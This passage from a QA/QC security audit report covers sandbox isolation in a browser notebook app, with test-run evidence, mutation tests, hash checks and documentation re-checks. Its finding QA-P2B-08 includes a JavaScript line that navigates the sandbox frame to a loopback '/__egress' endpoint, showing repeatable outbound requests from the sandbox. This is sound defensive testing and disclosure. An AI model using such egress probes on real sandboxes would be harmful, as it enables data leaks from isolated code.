`/__egress?nav=1` 200-HTML variant in the harness is a requirement of the row, not a convenience,
and the record states exactly that.

**S3-12 is non-vacuous (three mutations, `%TEMP%` copies only).** QA copied the app into
`%TEMP%`, inserted each mutation in a **comment-free host code path placed before
`async function executeJavaScript`** (i.e. *outside* the `executeJavaScript`…`executeHtml` slice the
**pre-existing** assertions cover, so only the **new** assertions can catch it) and ran S3-12 with
`NB_APP_PATH`:

| mutant | injected code | S3-12 result (chromium + firefox) | assertion that caught it |
| --- | --- | --- | --- |
| A | `function _qaMutantNewFunction() { return new Function('return 1')(); }` | **2 failed** (both browsers) | `spec.js:1044` — `expect(nfIndices.length).toBe(1)` → Expected 1, **Received 2** |
| B | `function _qaMutantEval() { return eval('1+1'); }` | **2 failed** (both browsers) | `spec.js:1048` — `expect(src.includes('eval(')).toBe(false)` → Expected false, **Received true** |
| C | `function _qaMutantTimer() { setTimeout('void 0', 10); }` | **2 failed** (both browsers) | `spec.js:1050` — `expect(/set(?:Timeout\|Interval)\s*\(\s*['"]/.test(src)).toBe(false)` → Expected false, **Received true** |

After all three mutations the repository app blob was re-verified as
`df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63` — **the repository app was never modified**. (For the
record: a first mutant placed *after* `executeHtml` was caught by the pre-existing
`expect(execBody).not.toContain('new Function')` at `spec.js:994`; QA discarded that placement
because it did not exercise the new assertions, and re-ran all three above.)

### 14.5 New finding

#### QA-P2B-08 — The disclosed bound "at most one outbound request per realm" is not exact for navigations that do not replace the document — **Low**

**Where:** the disclosure wording shared by handoff §14, trust model §"P2-B (N01)" and §4, and
record §1.2/§2 item 3/§9: *"issues **at most one outbound request per realm** before the load
counter marks the runner dead"*.

**What.** The bound is exact for the case S3-16 exercises — a navigation whose response **replaces**
the frame document (the 200-HTML target). It is **not** exact for a response that **aborts** the
navigation. Per the Fetch specification a `204`/`205` response to a navigation request aborts the
navigation and the current document is kept, so:

* the request **is** issued (and reaches the server), and
* **no `load` event fires**, so the realm-death counter never marks the runner dead.

The realm therefore survives and a later cell can navigate again.

**Reproduction (QA, both browsers, loopback HTTP, current app `c6b1936`):**

```js
// cell 1
location.href = 'http://127.0.0.1:<harness-port>/__egress';   // 204 -> navigation aborted
return 'NAV-ISSUED';
// cell 2: the same code
```

| observation | chromium/http | firefox/http |
| --- | --- | --- |
| harness hits after run 1 | **1** | **1** |
| Referer of that hit | `""` | `""` |
| runner still alive after run 1 | **yes** (frame present, error-log rows 0) | **yes** |
| harness hits after run 2 (a second cell navigates again) | **2** | **2** |
| a plain third run | `[3]` `Out: PLAIN-RUN` (the realm is fully functional) | `[3]` `Out: PLAIN-RUN` |

⇒ **two** outbound requests from the same realm, not one. The hardening still holds for every one of
them (the `referrerpolicy` attribute applies to every navigation the frame makes — the recorded
Referer was `""` on both hits).

**Impact.** Bounded and low:
* the opaque origin still cannot read host DOM/storage/cookies/app globals — the request can carry
  only cell-owned data or `nbVars` content, and no Referer;
* no host execution, no automatic amplification: every extra request requires the user to run
  another cell (one request per navigation attempt);
* the realistic case — a navigation to a real target URL, which replaces the document — remains
  exactly one request per realm, and the fail-closed death still follows.

**Remediation (documentation wording; QA did not edit the trust model, the record or the handoff —
they are the coder's and the auditor's artefacts).** Amend the shared disclosure sentence in
handoff §14, trust model §"P2-B (N01)" + §4 and record §1.2/§2/§9 to something like:

> "A JS cell can navigate its own sandbox frame. When the navigation replaces the frame document
> (the normal case for a real target) it issues **one** outbound request per realm and the load
> counter then marks the runner dead. A response that does **not** replace the document (e.g. 204)
> still issues the request but leaves the realm alive, so the request can be repeated by a later
> run — one request per navigation attempt, each requiring an explicit user Run. The request can
> carry only data the cell created or the user placed in `nbVars`; the opaque origin cannot read
> host DOM/storage/cookies/app globals; `referrerpolicy=no-referrer` suppresses the Referer.
> `navigate-to` is not implemented, so no CSP-only fix exists."

**Severity rationale: Low.** It is a precision issue in an already-disclosed residual, with no
host-data, host-reachability or auto-amplification consequence. It is nevertheless in the trust
model — the artefact the auditor reads for boundary claims — so it should be corrected before G2.

### 14.6 Scope guards (all re-verified)

| Guard | Result |
| --- | --- |
| No new dependency / build step / CI change | `git diff --stat 99188ce..c6b1936 -- package.json package-lock.json .github playwright.config.js` → **empty** |
| Storage keys unchanged | runtime: `Object.keys(localStorage)` = `["np_notebook_state"]`; source unchanged (`np_notebook_state`, `np_notebook_state_recovery`, `gemini_studio_bus`, `gemini_studio_transfer_queue_v1` all untouched) |
| `schemaVersion` unchanged | runtime: `JSON.parse(localStorage.getItem('np_notebook_state')).schemaVersion` = **1**; source untouched |
| Studio Bus contract unchanged | the app diff touches nothing in the Studio Bus / transfer-queue code |
| `outputModel` / renderer / export unchanged | the app diff touches nothing in `createOutputContext`, `renderOutputBlock(s)`, `toPersistedCell` or the export builders; runtime: the JSON export's top-level keys are exactly `['id','name','cells']`, `outputModel` absent |
| Markdown sanitizer unchanged | untouched by the diff; the P2-A security/strengthening specs (54 rows incl. the sanitizer battery) are green |
| Preview builders / resize handler unchanged | untouched; the app still has exactly one iframe selector, `document.querySelectorAll('iframe.html-preview-frame')`, and the runner frame carries **no** class → not matched |
| Python / SQL engines, native save/open unchanged | untouched by the diff |
| No output persistence | runtime after a reload: **0** `.cell-output .output-line` nodes; `outputModel` is transient (unchanged code) |
| `nbVars` never persisted | runtime: a value written only to `nbVars` appears in **neither** `np_notebook_state` **nor** the standalone-HTML export **nor** the JSON export (QA used a runtime-computed marker so the cell *source* could not account for it) |
| The runner frame is not serialized into exports | runtime: the exported standalone HTML contains **no** `<iframe`, **no** `nb-js-runner`, **no** `<script` (0 script tags) and **no** `on*=` handler — 1,223 bytes of inert document |
| The IIFE exposes no new `window.*` hooks | runtime: `Object.keys(window).filter(/nbVars\|jsRunner\|jsVar/i)` = **`[]`** on the current app (`["nbVars"]` on the legacy app) |
| The runner frame survives renderCells / tab switch / Clear Outputs / import | unchanged code + the green S3-06/S3-08 frame-count assertions; QA re-confirmed exactly **1** frame after boot, Clear-Outputs, adding a JS cell, adding a Python cell, deleting a cell (full rebuild) and a tab switch, still a child of `document.body`, with a working run afterwards |
| Runner frame attributes | `sandbox="allow-scripts"` (never `allow-same-origin`), `aria-hidden="true"`, `tabIndex = -1`, offscreen 1 px, `referrerpolicy="no-referrer"`, `data-nb-js-runner="1"`, `parentElement === document.body` — all four browser×origin combinations |

### 14.7 Evidence re-run by QA (exact counts)

| Check | Command | QA result |
| --- | --- | --- |
| P2-B spec | `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list` | **66 passed / 0 failed** — chromium **33** (16 @file + 16 @http + S3-12), firefox **33** (16 @file + 16 @http + S3-12) |
| P2-A regression | `npx playwright test tests/phase2-security.spec.js tests/phase2-qa-strengthening.spec.js --project=chromium --project=firefox --reporter=list` | **82 passed / 0 failed** — 41 per browser (phase2-security 27 + phase2-qa-strengthening 14) |
| Full matrix | `npx playwright test --project=chromium --project=firefox --reporter=list` | **382 passed / 0 failed** — chromium **191** (phase1-import 26, phase1-persistence 90, phase1-rollback 1, phase2b 33, phase2-qa-strengthening 14, phase2-security 27); firefox **191** (identical split) |
| Stability — attempt 1 | `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --repeat-each=5 --reporter=list` | **320 passed / 10 failed** — all 10 **Firefox** and all **wait-only**: 9 × `waitForApp` 60 s boot-selector timeouts (`helpers.js:232`) + 1 × the 60 s prompt-state poll (`spec.js:65`, received `"[ ]"`, the pre-click state). **Zero value-mismatch assertion failures.** |
| Stability — attempt 2 | same command | **330 passed / 0 failed** |
| Rollback compatibility | `npx playwright test tests/phase1-rollback.spec.js --project=chromium --project=firefox --reporter=list` | **2 passed / 0 failed** (1 per browser) |
| Test inventory | `npx playwright test --list` | **382 tests in 6 files** |
| Inline script syntax | `node tests/check-inline-syntax.mjs` | **OK** — `inline script 1: OK (149,248 chars)` |
| Syntax check of the checker | `node --check tests/check-inline-syntax.mjs` | exit 0 |
| Scoped diff check | `git diff --check 99188ce..c6b1936 -- scripts/ tests/ playwright.config.js package.json .github` and `git diff --check` | exit 0 (clean) |
| Pinned plan / rollback fixture / P2-A records | `git diff --stat 99188ce..c6b1936 -- notebook_studio_remediation_plan.md tests/fixtures/rollback-baseline.html docs/audit/` | **empty** — untouched |

**Negative control A — byte-exact pre-P2-B app `36865c9`:**

```powershell
cmd /c "git show 36865c9:scripts/notebook-studio.html > %TEMP%\nb-p2b-prefix-qa2.html"
git hash-object %TEMP%\nb-p2b-prefix-qa2.html   # 70c1af89a2164a1ae6ea693cbfdf07a02c301481
git rev-parse 36865c9:scripts/notebook-studio.html  # 70c1af89a2164a1ae6ea693cbfdf07a02c301481  (EQUAL)
(Get-Item …).Length                            # 165562
$env:NB_APP_PATH = "$env:TEMP\nb-p2b-prefix-qa2.html"
npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list
```

**Result: 54 failed / 12 passed (66 run)** — the record's §7 figure, re-derived.

| Row | chromium @file | chromium @http | firefox @file | firefox @http | Classification |
| --- | --- | --- | --- | --- | --- |
| S3-01 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-02 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-03 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-04 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-05 | **pass** | **pass** | **pass** | **pass** | **pre-green regression guard** |
| S3-06 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-07 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-08 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-09 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-10 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-11 | **pass** | **pass** | **pass** | **pass** | **pre-green regression guard** |
| S3-12 | FAIL (1/browser) | — | FAIL (1/browser) | — | targeted pre-fix failure (static guard) |
| S3-13 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |
| S3-14 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |
| S3-15 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |
| S3-16 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure — **fast and non-destructive** |
| S3-17 | **pass** | **pass** | **pass** | **pass** | **pre-green regression guard** |

Totals: 13 rows × 4 + S3-12 × 2 = **54 failed**; 3 rows × 4 = **12 passed** (S3-05, S3-11, S3-17).

Additional QA observations on this control:
* the `NB_APP_PATH override ACTIVE — every spec in this run targets: …` banner was visible;
* **zero suite-level boot timeouts** (`TimeoutError` / `Test timeout of` occurrences: **0**); every
  failure is an assertion failure (32 `toBe`, 14 `toContain`, 4 `toMatch`, 4 `toBeUndefined` = 54);
* the app booted on every row and was **not destroyed** by any row;
* **S3-16 fails fast and non-destructively**: QA captured the failure —
  `Expected substring: "JavaScript sandbox was terminated; reload the page"` / `Received string: "Out: HOST-REALM"`
  at `spec.js:913` — the `parent === window` guard returned `HOST-REALM` **before** any navigation,
  so the host page was never navigated away. Row durations: **853 ms** (chromium @http) and
  **1.5 s** (chromium @file);
* the whole control completed in **1.6 min**.

**Negative control B — byte-exact pre-QA-fix app `1eefb88` (targeted fix guard):**

```powershell
cmd /c "git show 1eefb88:scripts/notebook-studio.html > %TEMP%\nb-p2b-1eefb88-qa2.html"
git hash-object %TEMP%\nb-p2b-1eefb88-qa2.html   # 42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58
git rev-parse 1eefb88:scripts/notebook-studio.html  # 42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58  (EQUAL)
$env:NB_APP_PATH = "$env:TEMP\nb-p2b-1eefb88-qa2.html"
npx playwright test tests/phase2b-js-isolation.spec.js -g "S3-05" --project=chromium --project=firefox --reporter=list
```

**Result: 4 failed / 0 passed** — all four browser×origin combinations fail **at cell 6**
(`spec.js:428` → `runCellAndWait(page, 5)`), with the prompt stuck at `[*]`:

```
Error: expect(received).not.toBe(expected) // Object.is equality
Expected: not "[*]"
Call Log:
  - Timeout 60000ms exceeded while waiting on the predicate
    > 66 |   await expect.poll(() => prompt.textContent(), { timeout: 60000 }).not.toBe('[*]');
      at waitPromptLeaveRunning (tests/phase2b-js-isolation.spec.js:66:73)
      at runCellAndWait (tests/phase2b-js-isolation.spec.js:51:3)
      at tests/phase2b-js-isolation.spec.js:428:7
```

A clean, poll-bounded test failure — **not a suite hang**. Defect 1 is reproduced exactly as the
record §7.1 claims.

### 14.8 Identity (independently re-derived by QA)

| Item | Value |
| --- | --- |
| `git rev-parse HEAD` | `c6b19365737355f6168dfb01111fbb6d8b836a88` |
| `git rev-parse HEAD:scripts/notebook-studio.html` | `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63` |
| `git hash-object scripts/notebook-studio.html` | `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63` — **equal** (the working tree matches the commit) |
| SHA-256 of the working-tree app (CRLF checkout) | `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225` |
| Bytes | **192,430** |
| CRLF pairs / bare LF / bare CR | **4,872** / **0** / **0** — pure CRLF |
| LF-normalized bytes | **187,558** |
| LF-normalized SHA-256 | `57c28954cf5e9577dffe3e7691b1e8137ed3d630496f2c657366219cff191941` |
| Lines (`Measure-Object -Line` / non-blank) | **4,547** / **4,546** |
| `git diff --check` (batch and working tree) | exit 0 (clean) |
| Pinned plan + rollback fixture + P2-A records (`99188ce..c6b1936`) | unchanged (empty diff) |
| Negative-control blob `36865c9:scripts/notebook-studio.html` | `70c1af89a2164a1ae6ea693cbfdf07a02c301481`, 165,562 bytes, `git hash-object` **equal** |
| Negative-control blob `1eefb88:scripts/notebook-studio.html` | `42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58`, 186,501 bytes, `git hash-object` **equal** |
| Working tree at review start / end | clean (`git status --porcelain` empty) |

Every value matches the implementation record §4 and the cycle log.

### 14.9 Residual risks and blocked items (blocked ≠ passed)

**Blocked (not passed) — unchanged from §11 of this report:**

| Item | Status | Reason |
| --- | --- | --- |
| WebKit / any browser outside Chromium 159 / Firefox 159 | **BLOCKED** | Not installed in this environment; outside the committed matrix. The remediation adds only a standard `referrerpolicy` attribute and a message field — but WebKit behaviour is **unverified**. |
| CDN availability | **Environmental** | The stability flake (QA attempt 1: 10/330) is the documented CDN boot-budget class, already proven identical on unchanged Phase 1 code. |
| Real `sql.js` / real Pyodide + matplotlib | **BLOCKED** | Unchanged from P2-A: renderer-path doubles only. |
| A CSP mechanism forbidding a sandbox frame's self-navigation | **Not available** | `navigate-to` is unimplemented in Chromium and Firefox; no sandbox flag covers it ⇒ QA-P2B-01 cannot be closed by policy (the disclosure + the `referrerpolicy` hardening is the available mitigation). |
| The auditor decision and **G2** | **Not QA's** | `docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md` is still outstanding; **G2 is not declared here**. |

**Residual risks:**

1. **QA-P2B-08 (Low)** — the disclosed request-count bound is not exact for non-document-replacing
   navigation responses (§14.5). Requires a wording correction in handoff §14, the trust model and
   the record.
2. **QA-P2B-05 (Informational)** — the stability flake remains environmental; no assertion changed.
3. **QA-P2B-06 (Informational)** — O(messages) host-side error-log work; pre-existing, Phase-3 item.
4. **QA-P2B-07 (Low, documented residual)** — a host-side mid-run detach leaves that run pending;
   not reachable from cell code; Phase-3 lifecycle/timeout item.
5. **Self-navigation egress (disclosed)** — one request per navigation attempt; no host data; empty
   Referer; no host execution.
6. **No CPU / time / memory limit** — a runaway cell still blocks the main thread (Phase 3).
7. **In-realm interference** — the user code shares the realm with the bootstrap.
8. **`trackErrors` allowance lists are substring filters** and **`NB_APP_PATH` redirects the whole
   suite** — both unchanged from P2-A (the latter is no longer silent: the banner is printed).
9. **The sandbox realm's own console output is not captured by the app** — a cell's `console.log`
   goes to the browser devtools, not to the app's error log (by design).

### 14.10 What this re-verification did **not** cover (explicit)

* WebKit / Safari, or any browser outside Chromium 159 / Firefox 159 — including whether
  `referrerpolicy` on a sandboxed iframe behaves identically there.
* The `204`-navigation variant as a *supported* configuration: QA measured it as a bound-precision
  issue (QA-P2B-08), but did not evaluate whether the coder should instead make such navigations
  fail closed (e.g. by detecting the aborted navigation in the frame).
* Whether the auditor accepts the wording change proposed for QA-P2B-08 — that judgement is the
  auditor's.
* Behaviour with the CDNs unreachable; the boot failure was probed by stubbing an **API**, not by
  blocking the network.
* The real `sql.js` and real Pyodide/matplotlib execution paths (doubles only).
* The native File System Access save/open path against a real OS picker.
* The long-term maintainability of the single-file design and of the interaction of this batch with
  the Phase-3 timeout/cancellation work, beyond the QA-P2B-07 observation.
* QA did **not** modify the application, the tests, `tests/helpers.js`, the handoff, the trust model,
  the implementation record, the cycle log, the pinned plan, `tests/fixtures/rollback-baseline.html`
  or any prior audit/QA report. The only change committed by QA is **this append**. Nothing was
  pushed, merged, reset, cleaned, stashed or switched.

### 14.11 Repository state after this re-verification

* Branch: `wp/phase1` (unchanged; nothing pushed, merged, reset, cleaned, stashed or switched).
* Application blob unchanged: `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`.
* QA commit on top of `c6b1936`: **this report append only**
  (`docs/audit/Notebook_Studio_Phase2B_QAQC.md`, §14 appended; §§1–13 untouched).
* Temporary diagnostic scripts and the three S3-12 mutant copies lived **outside** the repository
  (`%TEMP%\nb-qa-*.mjs`, `%TEMP%\nb-qa-mut2-*.html`) and are not part of the commit; the repository
  app blob was re-verified as `df4aeb87…` after every mutation, and `git status --porcelain` is
  empty.

---

## 15. Post-remediation doc re-check — QA-P2B-08 and §1.1 (December 2, 2026)

Reviewer: QA/QC (independent). Subject: coder doc-only correction commit `37ea234` on top of QA's own
re-verification commit `23733c9` (which itself sits on `c6b1936`). Binding spec:
`docs/remediation/Notebook_Studio_Phase2B_Handoff.md` (§1–§13 + §14). Trust contract:
`docs/security/Notebook_Studio_Trust_Model.md`. Nothing was pushed, merged, reset, cleaned, stashed
or switched; the application was **not** edited by QA.

### 15.1 Verdict

| Item | Verdict |
| --- | --- |
| **QA-P2B-08** (Low) — the over-broad request-count bound in the self-navigation disclosure | **CLOSED** |
| **Record §1.1** — the stale `console.table` "must not swallow stringify throws" row | **CORRECTED** |
| **QA-P2B-09** (new, Low, informational) — the append-only cycle log still carries the superseded `console.table` phrasing in one historical batch entry | **OPEN (non-blocking, informational)** |

Overall for this batch: **PASS**. The correction is documentation-only and complete at every
location QA listed, the application is **byte-identical**, and **no test assertion changed**. The
acceptance criterion for §1.1 — *"no remaining record text claims the old code swallowed the
throw"* — is met. One cosmetic residual remains in the **append-only cycle log** (QA-P2B-09); it is
a historical batch entry that is immediately followed by its own correction, it is not a security
claim, and QA did not edit it (the cycle log is the coder's artefact).

**P2-B is still not declared by QA. The independent auditor decides P2-B and G2.**

### 15.2 Exact diff scope

`git diff --stat 23733c9..37ea234` lists exactly five files and nothing else:

| File | Change |
| --- | --- |
| `docs/remediation/Notebook_Studio_Phase2B_Handoff.md` | §14 disclosure block, the S3-16 row description, and a new "Addendum amendment" note (line 519) |
| `docs/security/Notebook_Studio_Trust_Model.md` | the "P2-B (N01)" paragraph and the §4 residual bullet |
| `docs/remediation/Notebook_Studio_Phase2B_Implementation_Record.md` | §1.1 `console.table` row, §1.2 disclosure + hardening rows, the new **§1.3**, §2 item 3, §5 S3-16 line, §8, §9 |
| `docs/remediation/Notebook_Studio_Cycle_Log.md` | the QA-remediation entry corrected **in place**, plus a new doc-only-correction entry |
| `tests/phase2b-js-isolation.spec.js` | the S3-16 title string and its header comment |

**`git diff 23733c9..37ea234 -- scripts/` is EMPTY** — the application is byte-identical.

Unchanged in this batch (verified): `tests/helpers.js`, `notebook_studio_remediation_plan.md`,
`tests/fixtures/`, and every prior audit report (P2-A QA/QC, P2-A auditor decision, the Phase 1
follow-up auditor decision) — `git diff --stat` over those paths is empty.

### 15.3 The application is byte-identical (re-verified)

| Item | Value |
| --- | --- |
| `git rev-parse HEAD` | `37ea234f2e23b942d2293e3e05a996781c375f6d` |
| `git rev-parse HEAD:scripts/notebook-studio.html` | **`df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`** — the required value, and equal to the blob at `c6b1936`, `23733c9` and `6df165b`'s successor |
| `git hash-object scripts/notebook-studio.html` | `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63` — **equal** (working tree matches the commit) |
| SHA-256 (CRLF checkout) | `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225` |
| Bytes | **192,430** |
| CRLF pairs / bare LF / bare CR | **4,872** / **0** / **0** |
| LF-normalized bytes / SHA-256 | **187,558** / `57c28954cf5e9577dffe3e7691b1e8137ed3d630496f2c657366219cff191941` |
| Lines (`Measure-Object -Line` / non-blank) | **4,547** / **4,546** |
| `git diff --check` (working tree and scoped `23733c9..37ea234`) | exit 0 (clean) |

Identical to the identity recorded in §14.8 — **nothing about the app moved**.

### 15.4 The spec diff changes no test logic

`git diff 23733c9..37ea234 -- tests/phase2b-js-isolation.spec.js` is **two hunks**: the S3-16
header comment block (comment lines only) and the S3-16 `test(...)` title string.

QA's mechanical verification (comparing the two revisions directly):

* **the S3-16 test body is byte-identical** — 2,454 bytes vs 2,454 bytes, `BODY byte-identical: true`;
* **exactly one** test title changed out of 17 (S3-16's); every other test title and body is
  identical;
* a scan of the changed lines shows **no** non-comment, non-title line was touched.

The assertions QA was told to re-check are all **unchanged** in the current file:

| item | current text | status |
| --- | --- | --- |
| the 200 nav target | `const navUrl = egressBase + '/__egress?nav=1';` → `"location.href = '" + navUrl + "';",` | **unchanged** |
| the hit assertion | `await expect.poll(() => h.egressHits(), { timeout: 10000 }).toBe(1);` and `expect(h.egressHits()).toBe(1);` | **unchanged** |
| the empty-Referer assertion | `expect(h.lastEgressReferer()).toBe('');` | **unchanged** |
| the sticky / second-run assertion | `expect(out2).toContain('JavaScript sandbox was terminated; reload the page');` … `expect(h.egressHits()).toBe(1);` | **unchanged** |
| the frame-count assertion | `expect(await page.evaluate(() => document.querySelectorAll('iframe[data-nb-js-runner]').length)).toBe(1);` | **unchanged** |
| the rest of the row | `toContain('…terminated…')`, `not.toContain('Out:')`, `not.toContain('HOST-REALM')`, prompt `[!]`, `window.__navRun` undefined, `mon.expectNone()` | **unchanged** |

**S3-16 re-run:** `npx playwright test tests/phase2b-js-isolation.spec.js --grep "S3-16" --project=chromium --project=firefox --reporter=list` → **4 passed / 0 failed** (chromium @file 914 ms, chromium @http 1.0 s, firefox @http 2.5 s, firefox @file 2.7 s).

**Test inventory:** `npx playwright test --list` → **382 tests in 6 files** (unchanged).

### 15.5 The corrected disclosure, checked against QA's own §14.5 reproduction

QA's §14.5 measurement (Chromium **and** Firefox, loopback HTTP, current app): a cell navigating to
the **204** `/__egress` issued the request (**hit 1**), the **document was not replaced**, **no
`load` event fired**, the **runner stayed alive** (frame present, error-log rows 0), a **second**
cell navigating again produced **hit 2**, the **Referer was empty on both hits**, and a plain third
run still produced `Out: PLAIN-RUN` (the realm fully functional).

Every edited location now states **both** cases and retains the invariants. QA checked each one:

| # | Location | states (1) committing case | states (2) non-committing case | invariants retained |
| --- | --- | --- | --- | --- |
| 1 | **handoff §14**, QA-P2B-01 disclosure block (lines 487–500) | ✔ "When the navigation replaces the frame document (the normal case for a real target) it issues one outbound request per realm and the load counter then marks the runner dead." | ✔ "A response that does not replace the document (e.g. 204) still issues the request but leaves the realm alive, so the request can be repeated by a later run — one request per navigation attempt, each requiring an explicit user Run." | ✔ cell-owned/`nbVars` data only; ✔ opaque origin cannot read host DOM/storage/cookies/app globals; ✔ `referrerpolicy=no-referrer` suppresses the Referer; ✔ `navigate-to` not implemented → no CSP-only fix; ✔ **no claim of a fix** (the channel stays a disclosed residual) |
| 2 | **handoff §14**, S3-16 added-rows line (line 511) | ✔ "for the COMMITTING case — a document-replacing navigation: one harness hit per realm, empty Referer, fail-closed death, sticky dead state, no additional hit on a second run, exactly one runner frame" | (not applicable — the row exercises the committing case only) | ✔ "on the `36865c9` control the `parent === window` guard makes it fail fast and non-destructively" retained |
| 3 | **handoff §14**, new "Addendum amendment" note (line 519) | ✔ records that §14 was amended per **QA-P2B-08** and that "§1–§13 above are unchanged" | ✔ names the committing-vs-non-committing distinction | ✔ states "No security statement was weakened" |
| 4 | **trust model**, "P2-B (N01)" paragraph (lines 17–26) | ✔ verbatim committing case | ✔ verbatim non-committing case ("one request per navigation attempt, each requiring an explicit user Run") | ✔ all six invariants retained, including the "the harness records the Referer when a policy does not suppress it, and records none from the runner frame on both browsers" verification clause |
| 5 | **trust model §4** residual bullet (lines 118–127) | ✔ verbatim committing case | ✔ verbatim non-committing case | ✔ all invariants; ✔ the "Every other egress mechanism (fetch/XHR/WebSocket/EventSource/beacon/image/import()/external scripts/workers/iframes) is CSP-blocked" enumeration retained |
| 6 | **record §1.2** disclosure row (line 45) | ✔ verbatim committing case | ✔ verbatim non-committing case | ✔ all invariants; ✔ "Handoff §14 records the same" |
| 7 | **record §1.2** hardening row (line 44) | ✔ "EVERY outbound navigation the frame makes (a cell can navigate the frame more than once when a non-document-replacing response leaves the realm alive — QA-P2B-08) can no longer carry the app URL/local path in a `Referer` header" — the previous "the runner frame's **single** disclosed outbound navigation" was **removed** because it was the same over-broad assumption | ✔ (the parenthetical) | ✔ empty-Referer + non-vacuity plumbing evidence retained |
| 8 | **record §1.3** (new, lines 54–92) | ✔ states the finding, quotes the corrected wording verbatim, and lists the corrected locations | ✔ states "2xx/3xx — the realistic case" vs "204/205/abort" | ✔ "No security statement was weakened … No claim of a fix was added — this remains a disclosed residual"; ✔ app byte-identical (`df4aeb87…`); ✔ "no test assertion changed — S3-16 remains valid because it exercises the COMMITTING (document-replacing 200) navigation"; ✔ "`--list` total is unchanged (382 tests in 6 files)" |
| 9 | **record §2** item 3 (lines 100–108) | ✔ "When the navigation replaces the frame document (the normal case for a real target) it issues one outbound request per realm and the runner then fails closed" | ✔ "a response that does not replace the document (e.g. 204) still issues the request but leaves the realm alive, so the request can be repeated by a later run — one request per navigation attempt, each requiring an explicit user Run" | ✔ cell-owned data; ✔ `referrerpolicy=no-referrer`; ✔ no CSP-only fix; ✔ "Stricter than before for every enumerated mechanism" retained |
| 10 | **record §5** S3-16 line (lines 181–186) | ✔ "for the COMMITTING case (a document-replacing navigation to the harness 200 target): one harness hit per realm, empty `Referer`, fail-closed death, sticky dead state, no additional hit on a second run, exactly one runner frame" | ✔ "(A non-committing response — 204/205/abort — issues the request without replacing the document, leaving the realm alive; QA-P2B-08.)" | ✔ "Boundary documentation, not an endorsement." |
| 11 | **record §8** (lines 316–327) | ✔ "for a document-replacing navigation (the S3-16 200 target), one outbound request per realm and then fail-closed death" | ✔ "a non-document-replacing response (204/205/abort) issues the request but leaves the realm alive (one request per navigation attempt — QA-P2B-08)" | ✔ "every request carries an empty `Referer` (`referrerpolicy=no-referrer`) and no host execution ever happens" |
| 12 | **record §9** residual (lines 330–342) | ✔ verbatim committing case | ✔ verbatim non-committing case | ✔ all invariants; ✔ "Every enumerated subresource mechanism … is CSP-blocked (S3-04)" |
| 13 | **cycle log**, QA-remediation entry corrected in place (line 378) | ✔ "when the navigation replaces the frame document (the S3-16 200 target) it issues one outbound request per realm and the load counter then marks the runner dead" | ✔ "a non-document-replacing response (204/205/abort) still issues the request but leaves the realm alive (one request per navigation attempt — corrected in place per QA-P2B-08)" | ✔ "carrying only cell-owned data; `navigate-to` unimplemented, no CSP-only fix; every enumerated subresource mechanism stays CSP-blocked" |
| 14 | **cycle log**, new doc-only-correction entry (line 381) | ✔ describes the correction and both cases | ✔ "a 204/205/abort response issues the request but does not replace the frame document and fires no load, so the realm stays alive and a later run can navigate again (QA observed 2 hits across two cells on both browsers, Referer empty on each)" | ✔ "No security statement weakened … no claim of a fix added — the channel remains a disclosed residual" |
| 15 | **spec** S3-16 title + comment | ✔ title now says "committing navigation: one request per realm, no Referer, fail-closed"; the comment names the COMMITTING case and points at QA-P2B-08 | ✔ the comment states "A NON-COMMITTING response (204/205/abort) issues the request WITHOUT replacing the document and leaves the realm alive, so the request can be repeated by a later run — see QA-P2B-08." | ✔ "This row is boundary documentation, not an endorsement of the channel." |

**Cross-check against QA's §14.5 reproduction — no overstatement, no understatement found.**
The corrected wording asserts exactly what QA measured: the committing case is one request per realm
followed by the fail-closed death; the non-committing case issues the request, leaves the realm
alive and can be repeated **by a later explicit run** (each requiring a user Run — QA's reproduction
did exactly that: two separate cell runs, then a plain third run that still worked). The retained
invariants — opaque origin, no host DOM/storage/cookies/app globals, no host execution, empty
Referer on every request, no CSP-only fix — are all re-verified in §14 and are **not** weakened
here. **Nothing in the corrected text claims the channel is closed or fixed**, and the word "fix"
appears only in the negative constructions ("no CSP-only fix exists").

**Grep sweep for the superseded phrasings.** QA grepped the editable documents for
`at most one outbound`, `no flood`, `one request per realm`, `one outbound request per realm`,
`single disclosed` and `harness hit per`. Every remaining hit **outside `docs/audit/`** is either
(a) the accurate committing-context sentence — handoff §14 (lines 491, 512), record §1.2 (45, 69),
§2 (103), §5 (182), §8 (320), §9 (333), trust model (21, 123), cycle log (378), and the S3-16
title/comment in the spec — or (b) an **explicitly labelled historical quote** of the superseded
finding — record §1.3 (lines 57–58: *"'issues at most one outbound request per realm before the
load counter marks the runner dead (no flood, no host execution)' — is exact only for a navigation
whose response REPLACES the frame document"*) and the cycle log's correction narrative (line 381:
*"the disclosed self-navigation bound 'at most one outbound request per realm (no flood)' was NOT
